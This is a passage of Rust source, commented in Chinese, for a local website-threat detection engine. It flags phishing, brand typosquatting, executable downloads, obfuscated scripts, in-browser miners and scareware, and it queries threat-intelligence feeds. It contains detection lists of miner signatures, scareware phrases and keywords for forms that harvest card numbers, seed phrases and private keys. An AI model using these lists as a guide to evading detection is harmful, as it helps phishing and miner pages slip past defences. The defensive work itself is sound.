//! 站点安全与恶意行为检测引擎。
//!
//! 三层能力，全部只在本地做纯文本分析，绝不执行目标站点脚本：
//! 1. `analyze_site`：URL / 品牌仿冒 / 下载载荷 / 页面行为启发式；
//! 2. `ThreatFeedStore`：URLhaus / OpenPhish / Phishing Army 离线情报库（6h TTL）；
//! 3. `check_cloud_intel`：用户显式开启后才调用的 Google Safe Browsing / VirusTotal。

use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, RwLock};
use std::time::Duration;

use base64::Engine;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use url::Url;

use crate::db::kv;
use crate::netcore;

const FEED_TTL_MS: i64 = 6 * 60 * 60 * 1000;
const FEED_MAX_BYTES: usize = 8 * 1024 * 1024;
const FEED_TIMEOUT_SECS: u64 = 15;
const CLOUD_TIMEOUT_SECS: u64 = 8;

const URLHAUS_FEED: &str = "https://urlhaus.abuse.ch/downloads/text_recent/";
const OPENPHISH_FEED: &str = "https://openphish.com/feed.txt";
const PHISHING_ARMY_FEED: &str =
    "https://phishing.army/download/phishing_army_blocklist.txt";

/// 高滥用风险后缀：只在已有其他风险时叠加组合分，干净站点不单独触发。
const HIGH_RISK_TLDS: &[&str] = &[
    ".tk", ".ml", ".ga", ".cf", ".gq", ".zip", ".mov", ".top", ".xyz", ".click", ".loan",
    ".work", ".icu", ".buzz",
];

/// 可执行 / 脚本载荷扩展名。
const DANGEROUS_EXTS: &[&str] = &[
    ".exe", ".scr", ".bat", ".cmd", ".vbs", ".vbe", ".jse", ".wsf", ".hta", ".msi", ".ps1",
    ".lnk", ".iso", ".img", ".apk", ".dmg", ".pkg",
];

/// 官方软件分发域：直接下载可执行文件仅提示 low，不判高危。
const OFFICIAL_DISTRIBUTION: &[&str] = &[
    "github.com",
    "githubusercontent.com",
    "microsoft.com",
    "apple.com",
    "google.com",
    "mozilla.org",
    "sourceforge.net",
];

const MINER_SIGNATURES: &[&str] = &[
    "coinhive",
    "coin-hive",
    "cryptonight",
    "webminerpool",
    "minero.cc",
    "deepminer",
    "moneroocean",
    "authedmine",
];

const SCAREWARE_PHRASES: &[&str] = &[
    "您的电脑已感染病毒",
    "your computer is infected",
    "windows defender alert",
    "call microsoft support",
    "立即下载修复补丁",
];

struct ProtectedBrand {
    name: &'static str,
    /// 官方主域（含区域 / 子品牌域），仅用于「是否官方」判断。
    domains: &'static [&'static str],
    /// 参与编辑距离比对的核心主标签：只收录 >= 6 字符、无歧义的核心品牌词，
    /// 短词（live / youtu / okex / icbc / 1688 / gmail / tmall）与泛词绝不参与。
    typo_targets: &'static [&'static str],
    keywords: &'static [&'static str],
}

/// 独立品牌 / 通用名词：与某官方主标签编辑距离很近但本身合法，绝不参与形近判定。
const INDEPENDENT_LABELS: &[&str] = &["gitlab", "openapi", "opencl", "opengl", "opensearch"];

/// 开发者托管 / 问答平台：无敏感表单时不做子域品牌冒充判定。
const DEVELOPER_PLATFORM_SUFFIXES: &[&str] = &[
    "github.io",
    "stackexchange.com",
    "pages.dev",
    "vercel.app",
    "netlify.app",
    "web.app",
    "appspot.com",
];

/// 常被仿冒品牌与官方主域白名单（大小写不敏感）。
const BRANDS: &[ProtectedBrand] = &[
    ProtectedBrand {
        name: "支付宝",
        domains: &["alipay.com", "alipay.cn", "antgroup.com"],
        typo_targets: &["alipay"],
        keywords: &["alipay", "支付宝"],
    },
    ProtectedBrand {
        name: "微信",
        domains: &["weixin.qq.com", "wechat.com", "qq.com", "tencent.com", "weixin.com"],
        typo_targets: &["wechat", "weixin", "tencent"],
        keywords: &["wechat", "weixin", "微信", "腾讯", "tencent", "qq"],
    },
    ProtectedBrand {
        name: "淘宝",
        domains: &[
            "taobao.com",
            "tmall.com",
            "alibaba.com",
            "aliexpress.com",
            "1688.com",
            "aliyun.com",
            "alibabacloud.com",
        ],
        typo_targets: &["taobao", "alibaba", "aliexpress"],
        keywords: &["taobao", "tmall", "alibaba", "淘宝", "天猫", "阿里巴巴", "阿里云"],
    },
    ProtectedBrand {
        name: "京东",
        domains: &["jd.com", "jingdong.com"],
        typo_targets: &["jingdong"],
        keywords: &["jingdong", "京东", "jd"],
    },
    ProtectedBrand {
        name: "百度",
        domains: &["baidu.com", "baidu.cn"],
        typo_targets: &[],
        keywords: &["baidu", "百度"],
    },
    ProtectedBrand {
        name: "工商银行",
        domains: &["icbc.com.cn", "icbc.com"],
        typo_targets: &[],
        keywords: &["icbc", "工商银行", "工行"],
    },
    ProtectedBrand {
        name: "建设银行",
        domains: &["ccb.com", "ccb.com.cn"],
        typo_targets: &[],
        keywords: &["ccb", "建设银行", "建行"],
    },
    ProtectedBrand {
        name: "农业银行",
        domains: &["abchina.com", "abchina.com.cn"],
        typo_targets: &["abchina"],
        // 去掉泛词 abc：大量合法站点含 abc 片段
        keywords: &["abchina", "农业银行", "农行"],
    },
    ProtectedBrand {
        name: "中国银行",
        domains: &["boc.cn", "bankofchina.com"],
        typo_targets: &["bankofchina"],
        keywords: &["bankofchina", "中国银行", "中行", "boc"],
    },
    ProtectedBrand {
        name: "Apple",
        domains: &[
            "apple.com",
            "apple.com.cn",
            "apple.cn",
            "icloud.com",
            "icloud.com.cn",
        ],
        typo_targets: &["icloud"],
        keywords: &["apple", "icloud", "苹果"],
    },
    ProtectedBrand {
        name: "Google",
        domains: &[
            "google.com",
            "google.co.jp",
            "google.com.hk",
            "google.co.uk",
            "google.de",
            "gmail.com",
            "googleapis.com",
            "google-analytics.com",
            "gstatic.com",
            "youtube.com",
            "youtu.be",
            "goo.gl",
        ],
        typo_targets: &["google"],
        keywords: &["google", "gmail", "谷歌", "youtube"],
    },
    ProtectedBrand {
        name: "Microsoft",
        domains: &[
            "microsoft.com",
            "office.com",
            "office365.com",
            "office.net",
            "live.com",
            "outlook.com",
            "microsoftonline.com",
            "windows.com",
            "azure.com",
            "sharepoint.com",
        ],
        typo_targets: &["microsoft", "outlook", "office365"],
        // 去掉泛词 office：office 是普通英文单词，误报率极高
        keywords: &["microsoft", "office365", "outlook", "微软"],
    },
    ProtectedBrand {
        name: "PayPal",
        domains: &["paypal.com", "paypal.cn"],
        typo_targets: &["paypal"],
        keywords: &["paypal", "贝宝"],
    },
    ProtectedBrand {
        name: "Steam",
        domains: &["steampowered.com", "steamcommunity.com"],
        typo_targets: &["steampowered"],
        keywords: &["steam", "steampowered"],
    },
    ProtectedBrand {
        name: "GitHub",
        // 不含 github.io：`*.github.io` 是任意用户可托管的静态页，
        // 若算作官方域，仿冒 GitHub 登录页托管在 github.io 上即可绕过检测。
        // 无敏感表单的开发者平台子域由 `DEVELOPER_PLATFORM_SUFFIXES` 单独豁免。
        domains: &[
            "github.com",
            "github.dev",
            "github.blog",
            "githubusercontent.com",
        ],
        typo_targets: &["github"],
        keywords: &["github"],
    },
    ProtectedBrand {
        name: "GitLab",
        domains: &["gitlab.com"],
        typo_targets: &["gitlab"],
        keywords: &["gitlab"],
    },
    ProtectedBrand {
        name: "Binance",
        domains: &["binance.com", "binance.us"],
        typo_targets: &["binance"],
        keywords: &["binance", "币安"],
    },
    ProtectedBrand {
        name: "OKX",
        domains: &["okx.com", "okex.com"],
        typo_targets: &[],
        keywords: &["okx", "okex", "欧易"],
    },
    ProtectedBrand {
        name: "Coinbase",
        domains: &["coinbase.com"],
        typo_targets: &["coinbase"],
        keywords: &["coinbase"],
    },
    ProtectedBrand {
        name: "MetaMask",
        domains: &["metamask.io"],
        typo_targets: &["metamask"],
        keywords: &["metamask", "小狐狸钱包"],
    },
    ProtectedBrand {
        name: "OpenAI",
        domains: &["openai.com", "chatgpt.com", "openai.org"],
        typo_targets: &["openai", "chatgpt"],
        keywords: &["openai", "chatgpt", "gpt"],
    },
    ProtectedBrand {
        name: "Netflix",
        domains: &["netflix.com"],
        typo_targets: &["netflix"],
        keywords: &["netflix", "奈飞"],
    },
    ProtectedBrand {
        name: "Amazon",
        domains: &[
            "amazon.com",
            "amazon.cn",
            "amazon.co.uk",
            "amazon.co.jp",
            "amazon.de",
            "amazon.ca",
            "amazonaws.com",
        ],
        typo_targets: &["amazon"],
        keywords: &["amazon", "亚马逊"],
    },
    ProtectedBrand {
        name: "华为",
        domains: &["huawei.com", "hicloud.com"],
        typo_targets: &["huawei"],
        keywords: &["huawei", "华为"],
    },
    ProtectedBrand {
        name: "字节跳动",
        domains: &["bytedance.com", "douyin.com", "tiktok.com"],
        typo_targets: &["bytedance", "tiktok", "douyin"],
        keywords: &["bytedance", "douyin", "tiktok", "字节跳动", "抖音"],
    },
    ProtectedBrand {
        name: "网易",
        domains: &["163.com", "netease.com", "126.com"],
        typo_targets: &["netease"],
        keywords: &["netease", "网易"],
    },
];

// ---------------------------------------------------------------------------
// 配置与信号
// ---------------------------------------------------------------------------

/// 安全相关设置（云 Key 已在 AppState 解封，仅驻留内存）。
#[derive(Clone, Debug)]
pub struct ThreatSettings {
    /// 隐私总开关：关闭后不分析、不刷新情报、不解封任何云 Key。
    pub enabled: bool,
    pub enable_local_feeds: bool,
    pub enable_safe_browsing: bool,
    pub enable_virus_total: bool,
    pub safe_browsing_key: String,
    pub virus_total_key: String,
    pub trusted_domains: Vec<String>,
}

impl Default for ThreatSettings {
    fn default() -> Self {
        Self {
            enabled: true,
            enable_local_feeds: true,
            enable_safe_browsing: false,
            enable_virus_total: false,
            safe_browsing_key: String::new(),
            virus_total_key: String::new(),
            trusted_domains: Vec::new(),
        }
    }
}

impl ThreatSettings {
    /// 从 `settings.security` 读取非敏感字段；云 Key 由 AppState 单独解封注入。
    pub fn from_value(security: &Value) -> Self {
        let mut out = Self::default();
        let Some(map) = security.as_object() else {
            return out;
        };
        out.enabled = map
            .get("enabled")
            .and_then(Value::as_bool)
            .unwrap_or(true);
        out.enable_local_feeds = map
            .get("enableLocalFeeds")
            .and_then(Value::as_bool)
            .unwrap_or(true);
        // 云提供商独立开关；兼容旧版单一 cloudEnabled
        let legacy_cloud = map
            .get("cloudEnabled")
            .and_then(Value::as_bool)
            .or_else(|| map.get("enableCloudIntel").and_then(Value::as_bool))
            .or_else(|| {
                map.get("cloudIntel")
                    .and_then(|cloud| cloud.get("enabled"))
                    .and_then(Value::as_bool)
            })
            .unwrap_or(false);
        out.enable_safe_browsing = map
            .get("enableSafeBrowsing")
            .and_then(Value::as_bool)
            .unwrap_or(legacy_cloud);
        out.enable_virus_total = map
            .get("enableVirusTotal")
            .and_then(Value::as_bool)
            .unwrap_or(legacy_cloud);
        out.trusted_domains = map
            .get("trustedDomains")
            .and_then(Value::as_array)
            .map(|items| {
                items
                    .iter()
                    .filter_map(Value::as_str)
                    .map(|item| item.trim().to_ascii_lowercase())
                    .filter(|item| !item.is_empty())
                    .collect()
            })
            .unwrap_or_default();
        out
    }

    /// 是否需要发起云端查询（总开关 + 至少一个提供商开关 + 对应 Key 非空）。
    pub fn cloud_ready(&self) -> bool {
        self.enabled
            && ((self.enable_safe_browsing && !self.safe_browsing_key.trim().is_empty())
                || (self.enable_virus_total && !self.virus_total_key.trim().is_empty()))
    }

    /// 本地安全分析是否可用（隐私总开关）。
    pub fn analysis_enabled(&self) -> bool {
        self.enabled
    }
}

/// 单条威胁信号：返回给前端的全部字段均为纯文本。
#[derive(Clone, Debug)]
pub struct ThreatSignal {
    pub code: String,
    pub category: String,
    pub severity: String,
    pub weight: u32,
    pub message: String,
}

impl ThreatSignal {
    fn new(
        code: &str,
        category: &str,
        severity: &str,
        weight: u32,
        message: impl Into<String>,
    ) -> Self {
        Self {
            code: code.to_string(),
            category: category.to_string(),
            severity: severity.to_string(),
            weight,
            message: message.into(),
        }
    }

    fn to_json(&self) -> Value {
        json!({
            "code": self.code,
            "category": self.category,
            "severity": self.severity,
            "weight": self.weight,
            "message": self.message
        })
    }

    fn from_json(value: &Value) -> Option<Self> {
        let code = value.get("code").and_then(Value::as_str)?.to_string();
        Some(Self {
            code,
            category: value
                .get("category")
                .and_then(Value::as_str)
                .unwrap_or("behavior")
                .to_string(),
            severity: value
                .get("severity")
                .and_then(Value::as_str)
                .unwrap_or("medium")
                .to_string(),
            weight: value.get("weight").and_then(Value::as_u64).unwrap_or(0) as u32,
            message: value
                .get("message")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_string(),
        })
    }
}

#[derive(Default)]
struct SignalCollector {
    signals: Vec<ThreatSignal>,
    seen: HashSet<String>,
}

impl SignalCollector {
    fn push(&mut self, code: &str, category: &str, severity: &str, weight: u32, message: impl Into<String>) {
        if !self.seen.insert(code.to_string()) {
            return;
        }
        self.signals
            .push(ThreatSignal::new(code, category, severity, weight, message));
    }

    fn score(&self) -> u32 {
        self.signals.iter().map(|signal| signal.weight).sum::<u32>().min(100)
    }
}

/// 分析输入：复用巡检已下载的 PageSnapshot，避免二次 GET。
pub struct AnalyzeInput<'a> {
    pub original_url: &'a str,
    pub final_url: &'a str,
    pub status_code: i64,
    pub status_message: &'a str,
    pub redirected: bool,
    pub domain_changed: bool,
    pub content_type: &'a str,
    pub headers: &'a Value,
    pub html: &'a str,
    pub remote_title: &'a str,
    pub site_name: &'a str,
    pub whois: &'a Value,
    pub feeds: Option<&'a ThreatFeedSnapshot>,
    pub trusted_domains: &'a [String],
}

/// 巡检持有的安全上下文（情报快照 + 设置）。
pub struct InspectSecurity<'a> {
    pub feeds: Option<&'a ThreatFeedSnapshot>,
    pub settings: &'a ThreatSettings,
}

// ---------------------------------------------------------------------------
// Layer 1：静态与行为启发式
// ---------------------------------------------------------------------------

pub fn analyze_site(input: &AnalyzeInput<'_>) -> Value {
    let mut collector = SignalCollector::default();
    let final_host = host_of(input.final_url);
    let host = if final_host.is_empty() {
        host_of(input.original_url)
    } else {
        final_host.clone()
    };
    let registered = netcore::registrable_domain(&host);
    let local_host = is_local_host(&host);
    let html_lower = input.html.to_ascii_lowercase();
    let has_password = has_password_input(&html_lower);
    let sensitive_form = has_password || has_sensitive_fields(&html_lower);
    let high_risk_tld = high_risk_tld_of(&host);

    // ---- URL 结构（死链同样检测）----
    if punycode_or_homograph(&host) {
        collector.push(
            "PUNYCODE_HOMOGRAPH",
            "phishing",
            "high",
            35,
            "域名使用 Punycode 或易混淆字符伪装",
        );
    }
    if userinfo_obfuscated(input.original_url) || userinfo_obfuscated(input.final_url) {
        collector.push(
            "URL_USERINFO_OBFUSCATION",
            "phishing",
            "critical",
            65,
            "URL 使用 @ 凭据段伪装真实主机",
        );
    }
    check_brand_spoofing(
        input,
        &host,
        &registered,
        sensitive_form,
        &mut collector,
    );
    if netcore::is_public_ip_str(&host) && has_password {
        collector.push(
            "IP_HOST_LOGIN_FORM",
            "phishing",
            "high",
            40,
            "公网 IP 地址直接提供密码登录表单",
        );
    }
    if input.domain_changed && !local_host {
        let landing_risky = netcore::is_public_ip_str(&host)
            || host.contains("xn--")
            || high_risk_tld.is_some()
            || has_password;
        if landing_risky {
            let (severity, weight) = if has_password || input.redirected {
                ("high", 30)
            } else {
                ("medium", 30)
            };
            collector.push(
                "SUSPICIOUS_CROSS_DOMAIN_REDIRECT",
                "phishing",
                severity,
                weight,
                "跨主域跳转后落地页存在高风险特征",
            );
        }
    }
    if sensitive_form {
        if let Some(days) = whois_created_days(input.whois) {
            if (0..30).contains(&days) {
                collector.push(
                    "NEW_DOMAIN_WITH_LOGIN",
                    "phishing",
                    "medium",
                    30,
                    format!("新注册域名（{days} 天）提供密码/支付表单"),
                );
            } else if days < 90 {
                collector.push(
                    "NEW_DOMAIN_WITH_LOGIN",
                    "phishing",
                    "low",
                    15,
                    format!("较新注册域名（{days} 天）提供密码/支付表单"),
                );
            }
        }
    }
    if excessive_subdomain_credential(&host, &registered) {
        collector.push(
            "EXCESSIVE_SUBDOMAIN_CRED",
            "phishing",
            "medium",
            25,
            "多层子域叠加认证关键词",
        );
    }

    // ---- 病毒 / 恶意下载 ----
    check_payload_download(input, &host, &mut collector);
    check_meta_refresh(&html_lower, &mut collector);
    check_hidden_iframes(&html_lower, input.final_url, &registered, &mut collector);
    check_blob_dropper(&html_lower, &mut collector);

    // ---- 页面行为 ----
    let scheme = Url::parse(input.final_url)
        .map(|parsed| parsed.scheme().to_ascii_lowercase())
        .unwrap_or_default();
    if scheme == "http" && !local_host && has_password {
        collector.push(
            "HTTP_CLEARTEXT_PASSWORD",
            "behavior",
            "high",
            35,
            "明文 HTTP 页面包含密码输入框",
        );
    }
    check_cross_origin_form(&html_lower, &registered, &mut collector);
    check_obfuscated_eval(&html_lower, &mut collector);
    if MINER_SIGNATURES
        .iter()
        .any(|signature| html_lower.contains(signature))
    {
        collector.push(
            "CRYPTO_MINER_SIGNATURE",
            "behavior",
            "critical",
            65,
            "检测到浏览器挖矿脚本特征",
        );
    }
    check_scareware_or_clickfix(&html_lower, &mut collector);
    if input.status_message.contains("TLS 证书校验失败") {
        collector.push(
            "TLS_CERT_ERROR",
            "behavior",
            "high",
            35,
            "TLS 证书校验失败",
        );
    }

    // ---- 本地离线威胁情报 ----
    if let Some(feeds) = input.feeds {
        if let Some(signal) = feed_signal(input.final_url, input.original_url, feeds) {
            collector.push(
                &signal.code,
                "intel",
                "critical",
                90,
                signal.message,
            );
        }
    }

    // ---- 高风险后缀只做组合加分 ----
    if collector.score() > 0 {
        if let Some(tld) = high_risk_tld {
            collector.push(
                "HIGH_RISK_TLD_MULTIPLIER",
                "phishing",
                "low",
                15,
                format!("使用高滥用风险后缀 {tld}"),
            );
        }
    }

    let trusted = is_trusted(&host, input.trusted_domains);
    let analyzed = input.status_code > 0 || !input.html.trim().is_empty();
    let feeds_updated = input
        .feeds
        .map(|feeds| feeds.updated_at)
        .filter(|updated| *updated > 0);
    finalize(collector.signals, analyzed, trusted, feeds_updated)
}

fn host_of(raw: &str) -> String {
    Url::parse(raw.trim())
        .ok()
        .and_then(|parsed| netcore::normalized_host(&parsed))
        .unwrap_or_default()
}

fn host_key(host: &str) -> &str {
    host.trim_start_matches("www.")
}

pub(crate) fn is_local_host(host: &str) -> bool {
    let host = host.trim().to_ascii_lowercase();
    if host.is_empty() {
        return true;
    }
    // IP 字面量必须先判：IPv6 文本不含点，会被下面的单标签规则误判
    if let Ok(ip) = host.trim_matches(['[', ']']).parse::<std::net::IpAddr>() {
        return netcore::is_blocked_ip(ip);
    }
    if host == "localhost"
        || host.ends_with(".local")
        || host.ends_with(".lan")
        || host.ends_with(".localhost")
        || host.ends_with(".internal")
        || host.ends_with(".home.arpa")
    {
        return true;
    }
    // 无点单标签主机名只可能是内网 / hosts 映射，绝不能上送云端
    !host.contains('.')
}

fn host_matches_domain(host: &str, domain: &str) -> bool {
    host == domain || host.ends_with(&format!(".{domain}"))
}

fn high_risk_tld_of(host: &str) -> Option<&'static str> {
    HIGH_RISK_TLDS
        .iter()
        .copied()
        .find(|tld| host.ends_with(tld) && host.len() > tld.len())
}

/// Punycode / 同形异义字符检测：只检查主机段，绝不扫描路径与查询参数。
/// 否则 `/wiki/Москва` 这类俄语 / 希腊语维基条目会被误判。
fn punycode_or_homograph(host: &str) -> bool {
    if host.is_empty() {
        return false;
    }
    if host.contains("xn--") {
        return true;
    }
    host.chars().any(|ch| matches!(ch as u32, 0x0370..=0x04FF))
}

fn userinfo_obfuscated(raw: &str) -> bool {
    Url::parse(raw.trim())
        .map(|parsed| !parsed.username().is_empty() || parsed.password().is_some())
        .unwrap_or(false)
}

fn check_brand_spoofing(
    input: &AnalyzeInput<'_>,
    host: &str,
    registered: &str,
    sensitive_form: bool,
    collector: &mut SignalCollector,
) {
    if host.is_empty() {
        return;
    }
    let declared = format!("{} {}", input.remote_title, input.site_name).to_ascii_lowercase();
    // 品牌声明只认「短标题」：长篇技术文章 / 博客标题不参与 impersonation 判定
    let declared_is_short = {
        let title = input.remote_title.trim();
        let site = input.site_name.trim();
        let candidate = if !site.is_empty() { site } else { title };
        candidate.chars().count() <= 60
            && !title.contains(" - ")
            && !title.contains(" | ")
            && !title.contains(" — ")
    };
    let subdomain = host.strip_suffix(registered).unwrap_or("").trim_matches('.');
    let sub_labels: Vec<&str> = subdomain.split('.').filter(|item| !item.is_empty()).collect();
    let registered_label = registered.split('.').next().unwrap_or("");
    let developer_platform = DEVELOPER_PLATFORM_SUFFIXES
        .iter()
        .any(|suffix| host_matches_domain(host, suffix));
    for brand in BRANDS {
        let official = brand
            .domains
            .iter()
            .any(|domain| host_matches_domain(host, domain));
        if official {
            continue;
        }
        // 品牌词出现在非官方子域或连字符主域
        let ascii_keywords: Vec<&str> = brand
            .keywords
            .iter()
            .copied()
            .filter(|keyword| keyword.is_ascii())
            .collect();
        let contains_keyword = |text: &str| {
            ascii_keywords.iter().any(|keyword| {
                if keyword.len() <= 4 {
                    // 短品牌词（QQ / JD / BOC / GPT / OKX）只做词边界精确匹配，避免误伤
                    text.split(|ch: char| !ch.is_ascii_alphanumeric())
                        .any(|part| part.eq_ignore_ascii_case(keyword))
                } else {
                    text.contains(keyword)
                }
            })
        };
        // 开发者托管 / 问答平台：无敏感表单时不做子域冒充判定
        let subdomain_spoof = !developer_platform || sensitive_form;
        if subdomain_spoof
            && (sub_labels
                .iter()
                .any(|label| contains_keyword(&label.to_ascii_lowercase()))
                || (registered.contains('-') && contains_keyword(registered)))
        {
            // 单纯品牌词出现在子域只算 high；叠加真实密码/敏感表单即升格为 critical
            let (severity, weight) = if sensitive_form {
                ("critical", 60u32)
            } else {
                ("high", 45u32)
            };
            collector.push(
                "BRAND_SUBDOMAIN_SPOOF",
                "phishing",
                severity,
                weight,
                format!("在非官方域名中冒用「{}」品牌", brand.name),
            );
        }
        // 标题 / 站点名明确冒充品牌（先用它参与后续升格判定）
        let declared_hit = declared_is_short
            && brand.keywords.iter().any(|keyword| {
                let lower = keyword.to_ascii_lowercase();
                if keyword.is_ascii() && keyword.len() <= 4 {
                    declared
                        .split(|ch: char| !ch.is_ascii_alphanumeric())
                        .any(|part| part == lower)
                } else {
                    declared.contains(&lower)
                }
            });
        // 形近替换精准碰撞 → critical；纯编辑距离 → medium，
        // 仅当叠加敏感表单或品牌标题声明时才升格为 critical
        let typo = brand_typo_match(brand, registered_label);
        if let Some(distance) = typo {
            let escalate = distance == 0 || sensitive_form || declared_hit;
            let (severity, weight) = if escalate {
                ("critical", 60u32)
            } else {
                ("medium", 30u32)
            };
            collector.push(
                "BRAND_TYPOSQUATTING",
                "phishing",
                severity,
                weight,
                format!("域名与「{}」官方域名高度形似", brand.name),
            );
        }
        if sensitive_form && declared_hit {
            collector.push(
                "BRAND_IMPERSONATION_FORM",
                "phishing",
                "critical",
                65,
                format!("页面冒充「{}」品牌并收集密码/敏感信息", brand.name),
            );
        }
    }
}

/// 形近碰撞判定。
/// - 返回 `Some(0)`：规范形（rn→m、0→o、1→l 等）后完全相同但原标签不同，如 `paypa1`；
/// - 返回 `Some(1|2)`：仅编辑距离命中（严格阈值，且排除已知独立品牌）；
/// - 返回 `None`：不是仿冒。
fn brand_typo_match(brand: &ProtectedBrand, registered_label: &str) -> Option<usize> {
    if registered_label.is_empty() {
        return None;
    }
    let candidate = registered_label.to_ascii_lowercase();
    if INDEPENDENT_LABELS.contains(&candidate.as_str()) {
        return None;
    }
    let normalized_candidate = normalize_brand_label(&candidate);
    for target in brand.typo_targets {
        let official = target.to_ascii_lowercase();
        if candidate == official {
            return None;
        }
        let normalized_official = normalize_brand_label(&official);
        if normalized_candidate == normalized_official {
            return Some(0);
        }
        // 纯编辑距离：>= 6 字符只允许 1；>= 9 字符才允许 2
        let distance = levenshtein(&normalized_candidate, &normalized_official);
        if official.len() >= 9 && distance == 2 {
            return Some(2);
        }
        if official.len() >= 6 && distance == 1 {
            return Some(1);
        }
    }
    None
}

fn normalize_brand_label(label: &str) -> String {
    label
        .to_ascii_lowercase()
        .replace("rn", "m")
        .replace("vv", "w")
        .replace('0', "o")
        .replace('1', "l")
}

fn levenshtein(left: &str, right: &str) -> usize {
    let left_chars: Vec<char> = left.chars().collect();
    let right_chars: Vec<char> = right.chars().collect();
    let mut prev: Vec<usize> = (0..=right_chars.len()).collect();
    let mut current = vec![0usize; right_chars.len() + 1];
    for (i, left_char) in left_chars.iter().enumerate() {
        current[0] = i + 1;
        for (j, right_char) in right_chars.iter().enumerate() {
            let cost = usize::from(left_char != right_char);
            current[j + 1] = (prev[j] + cost)
                .min(prev[j + 1] + 1)
                .min(current[j] + 1);
        }
        std::mem::swap(&mut prev, &mut current);
    }
    prev[right_chars.len()]
}

fn has_password_input(html_lower: &str) -> bool {
    let mut cursor = 0usize;
    while let Some(start) = netcore::find_tag_start(html_lower, cursor, "input") {
        let Some(end) = netcore::find_tag_end(html_lower, start) else {
            break;
        };
        let tag = &html_lower[start..=end];
        if netcore::attr(tag, "type")
            .map(|value| value.eq_ignore_ascii_case("password"))
            .unwrap_or(false)
        {
            return true;
        }
        cursor = end + 1;
    }
    false
}

/// 敏感字段关键词：只在表单内部的输入控件属性 / 标签文本里查找。
const SENSITIVE_KEYWORDS: &[&str] = &[
    "cardnumber",
    "card number",
    "cvv",
    "mnemonic",
    "seed phrase",
    "助记词",
    "私钥",
    "支付密码",
    "银行卡",
    "身份证",
];

/// 取所有 `<form>...</form>` 的内部区间（开标签之后到闭标签之前）。
fn form_blocks(html_lower: &str) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    let mut cursor = 0usize;
    while let Some(start) = netcore::find_tag_start(html_lower, cursor, "form") {
        let Some(open_end) = netcore::find_tag_end(html_lower, start) else {
            break;
        };
        let inner_start = open_end + 1;
        // 512KB 截断后 <form> 常常没有闭合标签：记录最后一段后必须 break，
        // 绝不能把 cursor 推到 len 之后（Release panic=abort 会闪退）。
        match html_lower[inner_start..].find("</form>") {
            Some(offset) => {
                let close = inner_start + offset;
                out.push((inner_start, close));
                cursor = close + "</form>".len();
            }
            None => {
                out.push((inner_start, html_lower.len()));
                break;
            }
        }
    }
    out
}

/// 区块内是否存在敏感输入：只看 `<input>` / `<textarea>` 的属性，以及 `<label>` 文本。
fn block_has_sensitive_input(block: &str) -> bool {
    for tag_name in ["input", "textarea"] {
        let mut cursor = 0usize;
        while let Some(start) = netcore::find_tag_start(block, cursor, tag_name) {
            let Some(end) = netcore::find_tag_end(block, start) else {
                break;
            };
            let tag = &block[start..=end];
            let mut haystack = String::new();
            for name in ["name", "id", "placeholder", "autocomplete", "aria-label", "type"] {
                if let Some(value) = netcore::attr(tag, name) {
                    haystack.push_str(&value);
                    haystack.push(' ');
                }
            }
            if sensitive_keyword_hit(&haystack) {
                return true;
            }
            cursor = end + 1;
        }
    }
    // `<label>CVV</label>` 这类紧邻文案同样是收集敏感信息的上下文
    let mut cursor = 0usize;
    while let Some(start) = netcore::find_tag_start(block, cursor, "label") {
        let Some(open_end) = netcore::find_tag_end(block, start) else {
            break;
        };
        let text_start = open_end + 1;
        // 未闭合 <label>：检查到区块末尾即止，不得让 cursor 越界
        let Some(offset) = block[text_start..].find("</label>") else {
            return sensitive_keyword_hit(&block[text_start..]);
        };
        let close = text_start + offset;
        if sensitive_keyword_hit(&block[text_start..close]) {
            return true;
        }
        cursor = close + "</label>".len();
    }
    false
}

/// 敏感词命中：`cvv` 强制词边界，避免 `cvvery` 之类误报。
fn sensitive_keyword_hit(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    SENSITIVE_KEYWORDS.iter().any(|keyword| {
        if *keyword == "cvv" {
            word_boundary_contains(&lower, "cvv")
        } else {
            lower.contains(keyword)
        }
    })
}

/// 词边界包含：命中位置前后不能是 ASCII 字母数字。
fn word_boundary_contains(text: &str, needle: &str) -> bool {
    let mut cursor = 0usize;
    while let Some(found) = text[cursor..].find(needle) {
        let start = cursor + found;
        let end = start + needle.len();
        let before_ok = text[..start]
            .chars()
            .next_back()
            .map(|ch| !ch.is_ascii_alphanumeric())
            .unwrap_or(true);
        let after_ok = text[end..]
            .chars()
            .next()
            .map(|ch| !ch.is_ascii_alphanumeric())
            .unwrap_or(true);
        if before_ok && after_ok {
            return true;
        }
        cursor = end.max(start + 1);
    }
    false
}

/// 页面是否存在敏感金融 / 助记词输入（仅扫描表单内部，绝不整页裸查）。
fn has_sensitive_fields(html_lower: &str) -> bool {
    form_blocks(html_lower)
        .iter()
        .any(|(start, end)| block_has_sensitive_input(&html_lower[*start..*end]))
}

/// 取所有 `<script ...>...</script>` 的脚本体。
fn script_blocks(html_lower: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut cursor = 0usize;
    while let Some(start) = netcore::find_tag_start(html_lower, cursor, "script") {
        let Some(open_end) = netcore::find_tag_end(html_lower, start) else {
            break;
        };
        let body_start = open_end + 1;
        // 截断 HTML 里 <script> 常无闭合：取到末尾后必须 break，否则 cursor 越界 panic
        match html_lower[body_start..].find("</script") {
            Some(offset) => {
                let close = body_start + offset;
                out.push(&html_lower[body_start..close]);
                cursor = close + 1;
            }
            None => {
                out.push(&html_lower[body_start..]);
                break;
            }
        }
    }
    out
}

fn check_payload_download(input: &AnalyzeInput<'_>, host: &str, collector: &mut SignalCollector) {
    let disposition = input
        .headers
        .get("contentDisposition")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_ascii_lowercase();
    let content_type = input.content_type.to_ascii_lowercase();
    let by_type = [
        "application/x-msdownload",
        "application/x-dosexec",
        "application/vnd.microsoft.portable-executable",
        "application/x-msi",
        "application/hta",
    ]
    .iter()
    .any(|value| content_type.contains(value));
    let extension = extension_in_url(input.final_url)
        .or_else(|| extension_in_url(input.original_url))
        .or_else(|| extension_in_text(&disposition))
        .or(if by_type { Some(".exe".to_string()) } else { None });
    let Some(extension) = extension else {
        return;
    };
    let official = OFFICIAL_DISTRIBUTION
        .iter()
        .any(|domain| host_matches_domain(host, domain));
    if official {
        collector.push(
